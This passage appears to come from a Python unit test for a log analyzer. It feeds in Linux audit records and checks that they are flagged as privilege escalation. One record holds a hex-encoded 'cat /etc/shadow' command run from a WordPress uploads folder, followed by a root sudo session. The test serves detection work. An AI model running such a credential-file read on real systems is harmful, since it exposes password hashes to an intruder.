        'type=USER_CMD msg=audit(1642999086.239:2230): pid=27966 uid=1002 auid=4294967295 ses=4294967295 msg=\'cwd="/var/www/intranet.smith.russellmitchell.com/wp-content/uploads/2022/01" cmd=636174202F6574632F736861646F77 terminal=pts/1 res=success\'',
        'type=USER_START msg=audit(1642999086.243:2232): pid=27966 uid=0 auid=4294967295 ses=4294967295 msg=\'op=PAM:session_open acct="root" exe="/usr/bin/sudo" hostname=? addr=? terminal=/dev/pts/1 res=success\'',
    ]
    result = analyze_text("\n".join(lines))
    assert "privilege_escalation" in {a.kind for a in result.events[0].attacks}
    assert "privilege_escalation" in {a.kind for a in result.events[1].attacks}
    assert "privilege_escalation" in {a.kind for a in result.events[2].attacks}


